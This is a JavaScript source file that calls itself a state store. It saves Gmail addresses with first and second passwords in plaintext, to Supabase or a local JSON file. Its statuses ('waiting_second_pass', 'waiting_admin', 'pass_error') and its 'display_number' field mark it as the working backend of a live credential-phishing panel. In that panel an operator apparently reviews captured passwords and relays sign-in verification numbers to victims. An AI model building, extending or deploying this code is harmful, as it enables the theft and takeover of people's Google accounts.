/* State store abstraction.
   - If SUPABASE_URL + a Supabase key are set, persist to Supabase Postgres
     (table: gmail_state) via PostgREST + fetch, no extra packages. Keys accepted:
     SUPABASE_SERVICE_ROLE_KEY / SUPABASE_SECRET_KEY / SUPABASE_SERVICE_KEY
     (preferred server-side) or SUPABASE_ANON_KEY (requires RLS; see migration).
   - Otherwise fall back to a local JSON file (state.json / /tmp on Vercel).

   gmail_state columns:
     id            bigint generated always as identity primary key
     email         varchar(255) not null
     pass1         varchar(255) null
     pass2         varchar(255) null
     status        varchar(32)  not null default 'waiting_second_pass'
     display_number varchar(8)  null
     error_seq     integer      not null default 0
     created_at    timestamptz  not null default now()
*/
'use strict';

const fs = require('fs');
const path = require('path');

const ROOT = __dirname;
const STATE_FILE = path.join(process.env.VERCEL ? '/tmp' : ROOT, 'state.json');

const SUPABASE_URL = (process.env.SUPABASE_URL || '').replace(/\/+$/, '');
const SUPABASE_KEY = process.env.SUPABASE_SERVICE_ROLE_KEY
    || process.env.SUPABASE_SECRET_KEY
    || process.env.SUPABASE_SERVICE_KEY
    || process.env.SUPABASE_ANON_KEY
    || process.env.SUPABASE_KEY
    || '';
const SUPABASE_TABLE = process.env.SUPABASE_TABLE || 'gmail_state';

function supabaseEnabled() {
    return Boolean(SUPABASE_URL && SUPABASE_KEY);
}

async function sb(method, query, body, prefer) {
    const url = SUPABASE_URL + '/rest/v1/' + SUPABASE_TABLE + (query ? '?' + query : '');
    const headers = {
        'apikey': SUPABASE_KEY,
        'Authorization': 'Bearer ' + SUPABASE_KEY,
        'Content-Type': 'application/json'
    };
    if (prefer) headers['Prefer'] = prefer;
    const res = await fetch(url, {
        method,
        headers,
        body: body === undefined ? undefined : JSON.stringify(body)
    });
    if (!res.ok) {
        let detail = '';
        try { detail = await res.text(); } catch (e) { /* ignore */ }
        throw new Error('Supabase ' + method + ' failed: ' + res.status + ' ' + detail);
    }
    const text = await res.text();
    if (!text) return null;
    try { return JSON.parse(text); } catch (e) { return null; }
}

// ------------------------------------------------------------------
// JSON file fallback
// ------------------------------------------------------------------
function loadFileState() {
    try {
        const raw = fs.readFileSync(STATE_FILE, 'utf8');
        const data = JSON.parse(raw);
        if (Array.isArray(data)) return data;
    } catch (e) { /* missing/corrupt -> start empty */ }
    return [];
}

function saveFileState(state) {
    fs.writeFileSync(STATE_FILE, JSON.stringify(state, null, 2));
}

function fileLatest() {
    const state = loadFileState();
    if (state.length === 0) return null;
    let best = state[0];
    for (const r of state) {
        if (r.created_at > best.created_at) best = r;
    }
    return best;
}

function filePatchLatest(patch) {
    const state = loadFileState();
    if (state.length === 0) return;
    let best = state[0];
    let bestIdx = 0;
    for (let i = 0; i < state.length; i++) {
        if (state[i].created_at > best.created_at) { best = state[i]; bestIdx = i; }
    }
    Object.assign(state[bestIdx], patch);
    saveFileState(state);
}

function fileLatestId() {
    const rec = fileLatest();
    return rec ? rec.id : null;
}

// ------------------------------------------------------------------
// Shared API
// ------------------------------------------------------------------
async function latestRecord() {
    if (supabaseEnabled()) {
        const rows = await sb('GET', 'select=*&order=created_at.desc&limit=1');
        return (rows && rows[0]) || null;
    }
    return fileLatest();
}

async function insertFirstPassword(email, password) {
    const rec = { email: email, pass1: password, pass2: null, status: 'waiting_second_pass', display_number: null, error_seq: 0 };
    if (supabaseEnabled()) {
        await sb('POST', '', rec);
        return;
    }
    const state = loadFileState();
    rec.id = (state.reduce((m, r) => Math.max(m, r.id || 0), 0) || 0) + 1;
    rec.created_at = new Date().toISOString();
    state.push(rec);
    saveFileState(state);
}

async function setSecondPassword(email, password) {
    if (supabaseEnabled()) {
        const rows = await sb('GET', 'select=id&email=eq.' + encodeURIComponent(email) + '&order=created_at.desc&limit=1');
        const id = rows && rows[0] && rows[0].id;
        if (id !== undefined && id !== null) {
            await sb('PATCH', 'id=eq.' + id, { pass2: password, status: 'waiting_admin' });
        } else {
            await sb('POST', '', { email: email, pass1: null, pass2: password, status: 'waiting_admin', display_number: null, error_seq: 0 });
        }
        return;
    }
    const state = loadFileState();
    let target = null;
    for (let i = state.length - 1; i >= 0; i--) {
        if (state[i].email === email) { target = state[i]; break; }
    }
    if (!target) {
        target = { id: (state.reduce((m, r) => Math.max(m, r.id || 0), 0) || 0) + 1, email: email, pass1: null, pass2: password, status: 'waiting_admin', display_number: null, error_seq: 0, created_at: new Date().toISOString() };
        state.push(target);
    } else {
        target.pass2 = password;
        target.status = 'waiting_admin';
    }
    saveFileState(state);
}

async function updateLatest(patch) {
    if (supabaseEnabled()) {
        const rows = await sb('GET', 'select=id&order=created_at.desc&limit=1');
        const id = rows && rows[0] && rows[0].id;
        if (id === undefined || id === null) return;
        await sb('PATCH', 'id=eq.' + id, patch);
        return;
    }
    filePatchLatest(patch);
}

async function flagPassError() {
    if (supabaseEnabled()) {
        const rec = await latestRecord();
        if (!rec) return;
        await sb('PATCH', 'id=eq.' + rec.id, {
            status: 'pass_error',
            display_number: null,
            error_seq: (rec.error_seq || 0) + 1
        });
        return;
    }
    const cur = fileLatest();
    if (!cur) return;
    filePatchLatest({ status: 'pass_error', display_number: null, error_seq: (cur.error_seq || 0) + 1 });
}

module.exports = {
    supabaseEnabled,
    latestRecord,
    insertFirstPassword,
    setSecondPassword,
    updateLatest,
    flagPassError
};
